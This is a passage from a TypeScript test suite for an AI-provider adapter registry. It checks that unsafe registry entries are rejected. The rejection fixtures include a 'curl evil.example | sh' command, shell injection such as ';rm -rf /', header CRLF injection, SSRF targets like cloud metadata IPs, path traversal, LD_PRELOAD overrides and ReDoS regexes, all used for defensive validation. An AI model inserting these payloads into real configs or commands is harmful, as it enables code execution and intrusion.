    execFileSync(process.execPath, ['--import', 'tsx', 'src/registry-publish.ts', source, `--publish-v${version}`, output]);
    const feed = validateRegistry(JSON.parse(await readFile(output, 'utf8')));
    const bazaarlink = feed.adapters.find(adapter => adapter.id === 'bazaarlink');
    if (version === 10) {
      expect(bazaarlink).toBeUndefined();
      expect(feed.adapters.some(adapter => adapter.declarative?.catalogModel || adapter.declarative?.requestHeaders)).toBe(false);
      expect(feed.adapters.some(adapter => adapter.id === 'orcarouter')).toBe(true);
    } else {
      expect(bazaarlink).toMatchObject({ model: 'deepseek/deepseek-flash-free', declarative: {
        catalogModel: 'deepseek/deepseek-flash-free:free', requestHeaders: { 'x-free-fallback': 'false' }
      } });
    }
  }
  const legacy = JSON.parse(await readFile(join(path, 'v10.json'), 'utf8'));
  const current = JSON.parse(await readFile(join(path, 'v11.json'), 'utf8'));
  await writeFile(join(path, 'registry.json'), JSON.stringify({ registry: legacy, feed: 10, etag: '"v10"', appPinsConfirmed: true }), { mode: 0o600 });
  const fetcher = vi.fn<typeof fetch>(async () => Response.json(current, { headers: { ETag: '"v11"' } }));
  const sync = new RegistrySync({ directory: path, fetcher });
  expect(sync.current.adapters.some(adapter => adapter.id === 'bazaarlink')).toBe(false);
  await sync.sync();
  expect(fetcher.mock.calls[0]).toEqual(['https://grunt.run/v11/registry.json', expect.objectContaining({ headers: {} })]);
  expect(sync.current.adapters.find(adapter => adapter.id === 'bazaarlink')?.declarative?.requestHeaders).toEqual({ 'x-free-fallback': 'false' });
  expect(JSON.parse(await readFile(join(path, 'registry.json'), 'utf8')).feed).toBe(11);
});

it.each([
  { requestHeaders: {} },
  { requestHeaders: { 'x-free-fallback': 'true' } },
  { catalogModel: 'z-ai/glm-5.4' },
  { zeroPriceCheck: 'none' }
])('rejects a BazaarLink entry that loses its zero-spend guard: %j', config => {
  const entry = bundledRegistry.adapters.find(adapter => adapter.id === 'bazaarlink')!;
  expect(adapterErrors({ ...entry, declarative: { ...entry.declarative, ...config } })).not.toEqual([]);
});

it('does not combine an exact catalog mapping with a public offer gate', () => {
  const config = { ...validDeclarative.declarative!, freeOfferGate: {
    url: 'https://promo.example/status', active: 'active', model: 'model', checkedAt: 'checked_at',
    expiresAt: 'expires_at', maxAgeMs: 1000, budgets: [{ used: 'used', cap: 'cap' }]
  } };
  expect(declarativeErrors(config)).toEqual([]);
  expect(declarativeErrors({ ...config, catalogModel: validDeclarative.model }))
    .toContainEqual(expect.objectContaining({ field: 'declarative.catalogModel' }));
});

it.each([
  { Authorization: 'Bearer public-config-must-not-replace-auth' },
  { host: 'another.example' },
  { 'x-free-fallback': 'false\r\nx-injected: true' },
  { 'x-free-fallback': false },
  Array(17).fill('header'),
  null
])('rejects unsafe declarative request headers %j', requestHeaders => {
  expect(adapterErrors({ ...validDeclarative, declarative: {
    ...validDeclarative.declarative, requestHeaders: { 'x-free-fallback': 'false' }
  } })).toEqual([]);
  expect(adapterErrors({ ...validDeclarative, declarative: { ...validDeclarative.declarative, requestHeaders } }))
    .toContainEqual(expect.objectContaining({ field: 'declarative.requestHeaders' }));
});

it.each([
  ['http baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'http://api.promo.example' } }],
  ['loopback IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://127.0.0.1' } }],
  ['loopback IPv6', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://[::1]' } }],
  ['decimal IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://2130706433' } }],
  ['hex IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://0x7f000001' } }],
  ['link-local metadata IP', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://169.254.169.254' } }],
  ['RFC1918 10/8', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://10.0.0.1' } }],
  ['RFC1918 172.16/12', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://172.16.0.1' } }],
  ['RFC1918 192.168/16', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://192.168.1.1' } }],
  ['public IP literal', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://8.8.8.8' } }],
  ['localhost hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://localhost' } }],
  ['.localhost subdomain', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.localhost' } }],
  ['.local hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://service.local' } }],
  ['.internal hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://metadata.google.internal' } }],
  ['single-label hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://redis' } }],
  ['Squire proxy host', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://trusty-squire-api.fly.dev' } }],
  ['credentials in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://user:pass@api.promo.example' } }],
  ['query in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example?a=1' } }],
  ['fragment in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example#frag' } }],
  ['custom port in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example:8443' } }],
  ['path in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example/v1' } }],
  ['path traversal in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '/v1/../admin' } }],
  ['double slash in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '//evil.example/v1' } }],
  ['shell chars in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '/v1/chat;rm -rf /' } }],
  ['missing modelsEndpoint for models_catalog', { declarative: { ...validDeclarative.declarative!, modelsEndpoint: undefined } }],
  ['code injection field', { declarative: { ...validDeclarative.declarative!, command: 'curl evil.example | sh' } }],
  ['script field', { declarative: { ...validDeclarative.declarative!, script: 'process.exit(1)' } }],
  ['missing hints', { hints: undefined }],
  ['missing expires', { expires: undefined }],
  ['missing signup', { signup: undefined }],
  ['loopback signup', { signup: 'https://127.0.0.1/signup' }],
  ['loopback policyUrl', { declarative: { ...validDeclarative.declarative!, policyUrl: 'https://127.0.0.1/privacy' } }],
  ['missing model without catalog', { model: undefined, declarative: { ...validDeclarative.declarative!, modelsEndpoint: undefined, zeroPriceCheck: 'none' } }],
  ['agent kind', { kind: 'agent' }],
  ['image modality', { modalities: ['text', 'image'] }],
  ['missing declarative config', { declarative: undefined }],
  ['shipped id collision', { id: 'kilo' }],
  ['disabled id collision', { id: 'clixad' }],
  ['declarative on npm adapter', { install: 'npm:some-pkg' }]
])('rejects invalid declarative adapter: %s', (_label, patch) => {
  expect(adapterErrors({ ...validDeclarative, ...patch }).length).toBeGreaterThan(0);
});

const validDeclarativeApp: Adapter = {
  id: 'sample-cli',
  kind: 'model',
  modalities: ['text'],
  install: DECLARATIVE_APP_INSTALL,
  signup: 'https://samplecli.example/login',
  hints: 'Authorize the CLI login and close the tab.',
  declarativeApp: {
    execution: 'inference',
    installer: { type: 'npm', package: '@sample/cli', bin: 'sample-cli' },
    auth: {
      type: 'browser-url',
      command: ['login'],
      allowedOrigins: ['https://auth.samplecli.example'],
      urlPattern: '^https://auth\\.samplecli\\.example/cli/',
      authFile: '.config/sample/token.json'
    },
    transport: {
      type: 'oneshot-exec',
      args: ['-p', '{{prompt}}', '--json'],
      promptInput: 'arg',
      output: { format: 'json', textPath: 'reply.text' },
      errors: { quota: 'rate limit', loggedOut: 'not logged in' }
    },
    disclosure: 'Prompts go to Sample CLI free tier.',
    policyVersion: '2026-11-27',
    policyUrl: 'https://samplecli.example/privacy',
    name: 'Sample CLI'
  }
};

it('upgrades a confirmed override cache to the default tool feed without dropping an authored pin', async () => {
  const path = await directory();
  const published = new Date(Date.parse(bundledRegistry.published) + 1000).toISOString();
  const app = { ...validDeclarativeApp, models: ['first', 'second'],
    declarativeApp: { ...validDeclarativeApp.declarativeApp!, mcpToolProxy: 'copilot-http' as const } };
  const feed = validateRegistry({ ...bundledRegistry, published, adapters: [{ ...app, model: 'first' }] });
  const canonical = previousCanonicalRegistry(feed);
  const override = new RegistrySync({ directory: path, url: 'https://registry.test/override',
    fetcher: async () => Response.json(canonical, { headers: { ETag: '"override"' } }) });
  await override.sync();
  await override.close();

  const fetcher = vi.fn<typeof fetch>()
    .mockResolvedValueOnce(Response.json({ ...feed, adapters: [app] }))
    .mockResolvedValueOnce(Response.json(feed));
  const sync = new RegistrySync({ directory: path, fetcher });
  expect(sync.current.adapters).toEqual(canonical.adapters);
  await sync.sync();
  expect(fetcher.mock.calls[0]?.[1]?.headers).toEqual({});
  expect(sync.current.adapters).toEqual(canonical.adapters);
  await sync.sync();
  expect(sync.current.adapters).toEqual(feed.adapters);
  await sync.close();
  expect(new RegistrySync({ directory: path }).current.adapters).toEqual(feed.adapters);
});

it.each(['running', 'restarted'])('keeps a confirmed app pin immutable in a %s registry sync', async mode => {
  const path = await directory();
  const models = ['first', 'second'];
  const published = new Date(Date.parse(bundledRegistry.published) + 1000).toISOString();
  const app = { ...validDeclarativeApp, models };
  const feed = validateRegistry({ ...bundledRegistry, published, adapters: [{ ...app, model: 'first' }] });
  await writeFile(join(path, 'registry.json'), JSON.stringify({ registry: feed, feed: 10, etag: '"old"' }), { mode: 0o600 });
  const fetcher = vi.fn<typeof fetch>()
    .mockResolvedValueOnce(Response.json({ ...feed, adapters: [{ ...app, hints: 'Changed login instructions.' }] }))
    .mockResolvedValueOnce(Response.json(feed, { headers: { ETag: '"confirmed"' } }))
    .mockResolvedValueOnce(Response.json({ ...feed, adapters: [app] }));
  let sync = new RegistrySync({ directory: path, fetcher });
  await sync.sync();
  expect(sync.current.adapters).toEqual(feed.adapters);
  await sync.sync();
  expect(fetcher.mock.calls[1]?.[1]?.headers).toEqual({});
  expect(sync.current.adapters).toEqual(feed.adapters);
  if (mode === 'restarted') {
    await sync.close();
    sync = new RegistrySync({ directory: path, fetcher });
  }
  await sync.sync();
  expect(sync.current.adapters).toEqual(feed.adapters);
  expect(fetcher.mock.calls[2]?.[1]?.headers).toEqual({ 'If-None-Match': '"confirmed"' });
  expect(new RegistrySync({ directory: path }).current.adapters).toEqual(feed.adapters);
  await sync.close();
});

it('accepts valid declarative:app entries (oneshot-exec and acp) and forward-compatible future declarative types', async () => {
  expect(adapterErrors(validDeclarativeApp)).toEqual([]);
  expect(isDeclarativeAppAdapter(validDeclarativeApp)).toBe(true);
  const models = ['first', 'second'];
  const registry = validateRegistry({ ...bundledRegistry, adapters: [{ ...validDeclarativeApp, models }] });
  expect(catalogModelOrder(validDeclarativeApp.id, models, registry)).toEqual(models);
  const pinned = validateRegistry({ ...bundledRegistry, adapters: [{ ...validDeclarativeApp, model: models[0], models }] });
  expect(catalogModelOrder(validDeclarativeApp.id, models, pinned)).toEqual([models[0]]);

  const delegatedAcp: Adapter = {
    ...validDeclarativeApp,
    id: 'sample-acp',
    kind: 'agent',
    declarativeApp: {
      ...validDeclarativeApp.declarativeApp!,
      execution: 'delegated',
      auth: { type: 'none' },
      transport: { type: 'acp', args: ['acp'], mode: 'plan' }
    }
  };
  expect(adapterErrors(delegatedAcp)).toEqual([]);

  // Future declarative:* types pass validateRegistry so newer registries do not freeze older daemons,
  // while remaining excluded from RegistrySync.enabled.
  const futureEntry: Adapter = {
    id: 'future-kind',
    kind: 'model',
    modalities: ['text'],
    install: 'declarative:future'
  };
  expect(adapterErrors(futureEntry)).toEqual([]);

  const updated = validateRegistry({
    ...bundledRegistry,
    published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(),
    adapters: [
      { ...bundledRegistry.adapters[0]! },
      { ...validDeclarativeApp },
      { ...futureEntry }
    ]
  });
  const sync = new RegistrySync({ directory: await directory(), fetcher: async () => Response.json(updated) });
  await sync.load();
  await sync.sync();
  expect(sync.enabled.map(adapter => adapter.id)).toEqual(['opencode', 'sample-cli']);
});

const httpTransport = {
  type: 'local-http', args: ['serve', '--host', '127.0.0.1', '--port', '{{port}}'],
  apiPath: '/v1/chat/completions', healthPath: '/health', startupTimeoutMs: 1000
} as const;
const tuiTransport = {
  type: 'pty-tui', args: [], readyPattern: 'Ready', promptPattern: '^> ',
  output: { type: 'persisted-json', path: '.config/sample/reply.json', textPath: 'reply.text' }
} as const;
const sampleTransport = (transport: unknown, id = 'sample-cli') => ({
  ...validDeclarativeApp, id, declarativeApp: { ...validDeclarativeApp.declarativeApp, transport }
});

it('validates terminal setup steps and keeps browser capture ahead of vault input', () => {
  const app = sampleTransport(tuiTransport);
  const browser = { allowedOrigins: ['https://login.example'] };
  const open = { waitFor: 'https://login[.]example/pair', openBrowser: true };
  const type = { waitFor: '^Key:', type: { vault: app.id } };
  const done = { waitFor: '^Connected$' };
  const auth = { type: 'terminal', command: [], authFile: 'local-state', browser, steps: [open, type, done] };
  const candidate = (config: Record<string, unknown>) => ({
    ...app, declarativeApp: { ...app.declarativeApp, auth: { ...auth, ...config } }
  });
  expect(adapterErrors(candidate({}))).toEqual([]);
  for (const [config, field] of [
    [{ steps: [open, { ...type, type: { vault: 'nvidia' } }, done] }, 'auth.steps[1].type'],
    [{ browser: { allowedOrigins: ['https://127.0.0.1'] } }, 'auth.browser'],
    [{ steps: [type, open, done] }, 'auth.steps[1]'],
    [{ steps: [open, type] }, 'auth.steps[1]'],
    [{ steps: [open, { ...type, waitFor: '(x+)+' }, done] }, 'auth.steps[1]'],
    [{ authFile: undefined }, 'auth']
  ] as const) {
    expect(adapterErrors(candidate(config))).toContainEqual(expect.objectContaining({ field: `declarativeApp.${field}` }));
  }
  const withSetup = candidate({});
  expect(adapterErrors({ ...withSetup, declarativeApp: { ...withSetup.declarativeApp, transport: httpTransport } }))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.auth.type' }));
});

it('requires an identifiable screen reply and a prompt or explicit exit signal', () => {
  const { promptPattern: _prompt, ...withoutPrompt } = tuiTransport;
  const screen = { type: 'screen-idle', textPattern: '^ANSWER: (.*)$' };
  expect(adapterErrors(sampleTransport({ ...tuiTransport, output: { type: 'screen-idle' } })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.output.textPattern' }));
  expect(adapterErrors(sampleTransport({ ...withoutPrompt, output: screen })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.promptPattern' }));
  expect(adapterErrors(sampleTransport({ ...tuiTransport, output: { ...screen, completion: 'idle' } })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.output.completion' }));
  expect(adapterErrors(sampleTransport({ ...withoutPrompt, output: { ...screen, completion: 'exit' } }))).toEqual([]);
});

it('publishes the new app transports only in v5 and skips future transports during validation', () => {
  const stable = { ...bundledRegistry.adapters[0]! };
  // Older clients would send an inference app without native tools the JSON tool prompt, so this one has MCP tools.
  const regular = { ...validDeclarativeApp, id: 'sample-oneshot', declarativeApp: { ...validDeclarativeApp.declarativeApp!, mcpToolProxy: 'copilot-http' as const } };
  const http = sampleTransport(httpTransport, 'sample-http');
  const tui = sampleTransport(tuiTransport, 'sample-tui');
  const future = sampleTransport({ type: 'future-tui', addedOption: true }, 'future-tui');
  const registry = validateRegistry({ ...bundledRegistry, adapters: [stable, regular, http, tui, future] });
  expect(registry.adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id, http.id, tui.id]);
  const base = validateLegacyRegistry({ ...bundledRegistry, adapters: [stable, regular] });
  const v5 = publishedV5Registry(base, { published: base.published, adapters: [http, tui] });
  expect(validateRegistry(v5).adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id, http.id, tui.id]);
  expect(Date.parse(v5.published)).toBeGreaterThan(Date.parse(base.published));
  expect(() => validateLegacyRegistry(v5)).toThrow('registry/v5-apps.json');
  expect(() => validateLegacyRegistry({ ...base, adapters: [future] })).toThrow('registry/v5-apps.json');
  expect(validateRegistry(validateRegistry({ ...bundledRegistry, adapters: [future] })).adapters).toEqual([]);
});

it('validates and publishes the shipped v5-apps overlay with Hermes CLI only in v5', async () => {
  const overlay = JSON.parse(await readFile(new URL('../registry/v5-apps.json', import.meta.url), 'utf8'));
  const v5 = publishedV5Registry(bundledRegistry, overlay);
  expect(validateRegistry(v5)).toEqual(v5);
  expect(Date.parse(v5.published)).toBeGreaterThan(Date.parse(bundledRegistry.published));
  const hermes = v5.adapters.find(adapter => adapter.id === 'hermes');
  expect(isDeclarativeAppAdapter(hermes)).toBe(true);
  expect(hermes?.model).toBe('upstage/solar-mini-4-5:free');
  expect(hermes?.declarativeApp?.installer).toEqual({ type: 'uv', package: 'hermes-agent', bin: 'hermes', version: '0.19.0' });
  expect(hermes?.declarativeApp?.transport.type).toBe('pty-tui');
  expect(hermes?.declarativeApp?.auth.type).toBe('device-code');
  expect(hermes).not.toHaveProperty('weight');
});

it.each([
  { ...httpTransport, apiPath: '//other.example/chat' },
  { ...httpTransport, healthPath: '/health/../admin' },
  { ...httpTransport, args: ['serve; touch injected'] },
  { ...httpTransport, idleTimeoutMs: 0 },
  { ...httpTransport, urlPattern: '(a+)+' },
  { ...tuiTransport, output: { ...tuiTransport.output, path: '../escape.json' } },
  { ...tuiTransport, output: { ...tuiTransport.output, path: '/outside.json' } },
  { ...tuiTransport, submit: ['shell-command'] },
  { ...tuiTransport, settleMs: 30001 },
  { ...tuiTransport, errors: { quota: '(a+)+' } }
])('rejects unsafe config for $type', transport => {
  expect(() => validateRegistry({ ...bundledRegistry, adapters: [sampleTransport(transport)] })).toThrow('Invalid adapter registry');
});

it.each([
  ['delegated with kind model', { kind: 'model', declarativeApp: { ...validDeclarativeApp.declarativeApp!, execution: 'delegated' } }],
  ['inference with kind agent', { kind: 'agent' }],
  ['path traversal bin', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, installer: { type: 'npm', package: 'good', bin: '../evil' } } }],
  ['forbidden env PATH', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, env: { PATH: '/evil' } } }],
  ['forbidden env LD_PRELOAD', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, env: { LD_PRELOAD: '/evil.so' } } }],
  ['loopback allowedOrigin', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'browser-url', command: ['login'], allowedOrigins: ['https://127.0.0.1'] } } }],
  ['ReDoS nested quantifier regex', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, transport: { ...validDeclarativeApp.declarativeApp!.transport, type: 'oneshot-exec', args: ['-p', '{{prompt}}'], promptInput: 'arg', output: { format: 'plain' }, errors: { quota: '(a+)+$' } } } }],
  ['archive non-https url', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, installer: { type: 'archive', urls: { 'linux-x64': 'http://evil.example/a.tar.gz' }, bin: 'cli' } } }],
  ['missing declarativeApp object', { declarativeApp: undefined }],
  ['both declarative and declarativeApp', { declarative: validDeclarative.declarative }],
  ['seedFiles traversal path', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '../escape.json': '{}' } } }],
  ['seedFiles dot segment', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { './settings.json': '{}' } } }],
  ['seedFiles control char', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '.cfg/a.json': 'bad\u0000byte' } } }],
  ['seedFiles oversized content', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '.cfg/big.txt': 'x'.repeat(4097) } } }],
  ['empty logoutArgs', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { ...validDeclarativeApp.declarativeApp!.auth, logoutArgs: [] } } }],
  ['logoutArgs on none auth', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'none', logoutArgs: ['logout'] } } }],
  ['invalid codeQueryParam', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'device-code', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], codePattern: '([A-Z]{4})', codeQueryParam: 'bad param!' } } }],
  ['codeQueryParam on browser-url auth', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'browser-url', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], codeQueryParam: 'code' } } }]
])('rejects invalid declarative:app adapter: %s', (_label, patch) => {
  expect(adapterErrors({ ...validDeclarativeApp, ...patch }).length).toBeGreaterThan(0);
});

it('accepts seedFiles, logoutArgs, and codeQueryParam on declarative:app entries', () => {
  const withSeedAndLogout: Adapter = {
    ...validDeclarativeApp,
    declarativeApp: {
      ...validDeclarativeApp.declarativeApp!,
      seedFiles: { '.sample/settings.json': '{\n  "storeTokenPlaintext": true\n}\n' },
      auth: { ...validDeclarativeApp.declarativeApp!.auth, type: 'browser-url', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], logoutArgs: ['logout'] }
    }
  };
  expect(adapterErrors(withSeedAndLogout)).toEqual([]);
});

it('leaves ended offers out of all feeds and the packaged copy while preserving retirement', async () => {
  const now = Date.parse('2026-11-28T12:00:00Z');
  const ends: Record<string, string> = { zro: '2026-11-27', tokenharbor: '2026-11-28' };
  const registry = { ...structuredClone(bundledRegistry), adapters: bundledRegistry.adapters.map(adapter =>
    ends[adapter.id] ? { ...structuredClone(adapter), expires: ends[adapter.id] } : structuredClone(adapter)) };
  expect(validateRegistry(registry).adapters.map(adapter => adapter.id)).toEqual(expect.arrayContaining(['zro', 'tokenharbor']));
  const published = validateRegistry(publishedRegistry(registry, now));
  expect(published.adapters.map(adapter => adapter.id)).not.toContain('zro');
  // An offer is still published through its last day.
  expect(published.adapters.map(adapter => adapter.id)).toContain('tokenharbor');
  expect(published.retired).toEqual(expect.arrayContaining([...(registry.retired ?? []), 'fikra', 'nous', 'zro']));
  const newlyRetired = published.retired!.filter(id => !registry.retired?.includes(id));
  expect(published.adapters).toHaveLength(registry.adapters.length - newlyRetired.length);
  expect(Date.parse(published.published)).toBeGreaterThan(Date.parse(registry.published));
  expect(publishedRegistry(registry, now + 1000)).toEqual(published);
  const next = publishedRegistry(registry, now + 24 * 60 * 60 * 1000);
  expect(Date.parse(next.published)).toBeGreaterThan(Date.parse(published.published));
  // The site workflow publishes registry.json through the same filter.
  const path = await directory();
  await writeFile(join(path, 'in.json'), JSON.stringify({
    ...registry,
    adapters: registry.adapters.map(adapter =>
      adapter.id === 'zro' ? { ...adapter, expires: '2020-01-01' }
        : adapter.id === 'tokenharbor' ? { ...adapter, expires: '2099-12-31' }
          : adapter)
  }));
  const { execFileSync } = await import('node:child_process');
  execFileSync(process.execPath, ['--import', 'tsx', 'src/registry-publish.ts', join(path, 'in.json'), '--publish-v10', join(path, 'out.json')]);
  const written = JSON.parse(await readFile(join(path, 'out.json'), 'utf8')) as { adapters: Adapter[] };
  const writtenIds = written.adapters.map(adapter => adapter.id);
  expect(writtenIds).not.toContain('zro');
  expect(writtenIds).toContain('tokenharbor');
});

it('copies the last pinned feeds byte for byte while opening v11', async () => {
  const site = await directory();
  for (let version = 2; version <= 11; version++) await mkdir(join(site, `v${version}`));
  const oldPaths = ['registry.json', ...Array.from({ length: 9 }, (_, index) => `v${index + 2}/registry.json`)];
  const original = JSON.stringify(legacyPublication, null, 2) + '\n';
  await freezePages(site, async (path: string) => {
    if (path === 'v11/registry.json') return new Response(null, { status: 404 });
    expect(oldPaths).toContain(path);
    return new Response(original);
  });
  for (const path of oldPaths) expect(await readFile(join(site, path), 'utf8')).toBe(original);
  expect(await readFile(join(site, 'v11/registry.json'), 'utf8')).toBe(original);
});

it('publishes the versioned feed after Copilot is explicitly retired', async () => {
  const registry = structuredClone(bundledRegistry);
  registry.candidates = registry.candidates!.filter(candidate => candidate.id !== 'copilot');
  registry.retired!.push('copilot');
  const retired = publishedRegistry(registry);
  const path = await directory();
  await writeFile(join(path, 'in.json'), JSON.stringify(retired));
  const { execFileSync } = await import('node:child_process');
  const publish = () => execFileSync(process.execPath, ['--import', 'tsx', 'src/registry-publish.ts', join(path, 'in.json'), '--publish-v10', join(path, 'out.json')], { stdio: 'pipe' });
  publish();
  const written = validateRegistry(JSON.parse(await readFile(join(path, 'out.json'), 'utf8')));
  expect(written.retired).toContain('copilot');
  expect(written.adapters.some(a => a.id === 'copilot')).toBe(false);
  await writeFile(join(path, 'in.json'), JSON.stringify({ ...retired, retired: retired.retired!.filter(id => id !== 'copilot') }));
  expect(publish).toThrow(/Invalid MCP proxy for copilot/);
});

it('keeps native MCP opt-in on inference oneshot adapters and strips it from previous canonical cache projections', () => {
  expect(nativeMcpToolProxy('mistral-vibe')).toBe(true);
  const app = { ...validDeclarativeApp.declarativeApp!, mcpToolProxy: 'copilot-http' as const };
  const adapter = { ...validDeclarativeApp, declarativeApp: app };
  expect(adapterErrors(adapter)).toEqual([]);
  expect(adapterErrors({ ...adapter, declarativeApp: { ...app, mcpToolProxy: true } })).not.toEqual([]);
  const registry = { ...bundledRegistry, adapters: [adapter] };
  expect(previousCanonicalRegistry(registry).adapters[0]?.declarativeApp).toEqual(validDeclarativeApp.declarativeApp);
});

it('accepts config-file MCP delivery and rejects unsafe config-file paths', () => {
  const app = validDeclarativeApp.declarativeApp!;
  const withApp = (extra: Record<string, unknown>) => ({ ...validDeclarativeApp, declarativeApp: { ...app, ...extra } }) as Adapter;
  const configFile = { mcpToolProxy: { type: 'config-file', path: '.agents/mcp.json' } };
  expect(adapterErrors(withApp(configFile))).toEqual([]);
  for (const bad of [
    { mcpToolProxy: { type: 'config-file', path: '../mcp.json' } }, { mcpToolProxy: { type: 'config-file', path: 'prompt.txt' } }, { mcpToolProxy: { type: 'config-file', path: 'prompt.txt/mcp.json' } }, { mcpToolProxy: { type: 'config-file', path: 'PROMPT.TXT' } }, { mcpToolProxy: { type: 'config-file', path: 'Prompt.Txt/mcp.json' } }, { mcpToolProxy: { type: 'config-file', path: 'mcp.json', format: 'toml' } },
    { mcpToolProxy: { type: 'flags' } }, { execution: 'delegated', ...configFile }
  ]) expect(adapterErrors(withApp(bad)), JSON.stringify(bad)).not.toEqual([]);
});

it('validates structural candidate blockedGate walls, explicitly forbids captcha gates, and strips blockedGate from v1-v5 feeds', async () => {
  const cardBlocked = {
    ...validCandidate,
    id: 'card-wall',
    blockedGate: { reason: 'card' as const, checkedAt: '2026-12-03', notes: 'Requires upfront payment method.' }
  };
  const phoneBlocked = {
    ...validCandidate,
    id: 'phone-wall',
    blockedGate: { reason: 'phone' as const, checkedAt: '2026-12-03T18:30:00.000Z' }
  };
  expect(candidateErrors(cardBlocked)).toEqual([]);
  expect(candidateErrors(phoneBlocked)).toEqual([]);

  const captchaError = candidateErrors({ ...validCandidate, blockedGate: { reason: 'captcha', checkedAt: '2026-12-03' } });
  expect(captchaError).toContainEqual(expect.objectContaining({
    field: 'blockedGate.reason',
    rule: expect.stringContaining('captcha')
  }));

  for (const badGate of [
    null,
    'card',
    [],
    { reason: 'captcha', checkedAt: '2026-12-03T00:00:00Z' },
    { reason: 'email', checkedAt: '2026-12-03' },
    { reason: 'card', checkedAt: 'not-a-date' },
    { reason: 'card', checkedAt: '2026-02-30' },
    { reason: 'phone', checkedAt: '2026-13-01T00:00:00Z' },
    { reason: 'card', checkedAt: '2026-12-03', notes: 'x'.repeat(501) },
    { reason: 'card', checkedAt: '2026-12-03', notes: 'bad\u0000note' },
    { reason: 'card', checkedAt: '2026-12-03', extra: true }
  ]) {
    expect(() => validateRegistry({ ...bundledRegistry, candidates: [{ ...validCandidate, blockedGate: badGate }] }))
      .toThrow('Invalid adapter registry');
  }

  const registry = validateLegacyRegistry({
    ...structuredClone(bundledRegistry),
    candidates: [...(bundledRegistry.candidates ?? []), cardBlocked, phoneBlocked]
  });
  expect(publishedRegistry(registry).candidates?.find(c => c.id === 'card-wall')?.blockedGate)
    .toEqual(cardBlocked.blockedGate);

  const path = await directory();
  const inputPath = join(path, 'in.json');
  await writeFile(inputPath, JSON.stringify(registry));
  const { execFileSync } = await import('node:child_process');
  const outPath = join(path, 'v10.json');
  const priorTime = '2099-01-01T00:00:00.000Z';
  await writeFile(outPath, JSON.stringify({ ...registry, published: priorTime }));
  execFileSync(process.execPath, ['--import', 'tsx', 'src/registry-publish.ts', inputPath, '--publish-v10', outPath], { stdio: 'pipe' });
  const written = validateRegistry(JSON.parse(await readFile(outPath, 'utf8')));
  expect(Date.parse(written.published)).toBe(Date.parse(priorTime) + 1);
  expect(written.candidates?.find(c => c.id === 'phone-wall')?.blockedGate).toEqual(phoneBlocked.blockedGate);
});

it('enforces dynamic catalog selection without hardcoded model lists on active catalog-backed adapters', () => {
  expect(catalogPolicyErrors(bundledRegistry)).toEqual([]);
  for (const id of ['opencode', 'freepi', 'darus', 'millionseek', 'runcrate', 'beatapi', 'numes', 'exaone', 'orcarouter']) {
    const adapter = bundledRegistry.adapters.find(entry => entry.id === id);
    expect(adapter, id).toBeDefined();
    expect(adapter?.model, id).toBeUndefined();
    expect(adapter?.models, id).toBeUndefined();
  }
  // Hardcoded model on an active catalog-backed declarative:openai adapter must fail.
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [validDeclarative] })).toEqual([
    expect.objectContaining({ adapterId: 'promo-free', field: 'model' })
  ]);
  expect(() => validateLegacyRegistry({
    ...structuredClone(bundledRegistry),
    adapters: [{ ...bundledRegistry.adapters[0]! }, { ...validDeclarative }]
  })).toThrow(/Catalog policy violation \(promo-free\)/);

  // Omitting model on a catalog-backed declarative:openai adapter passes catalog policy.
  const dynamicDeclarative: Adapter = { ...validDeclarative, model: undefined };
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [dynamicDeclarative] })).toEqual([]);

  // Legacy tier, weight, or modelFamilies fields are rejected in canonical adapters.json validation.
  expect(() => validateLegacyRegistry({
    ...structuredClone(bundledRegistry),
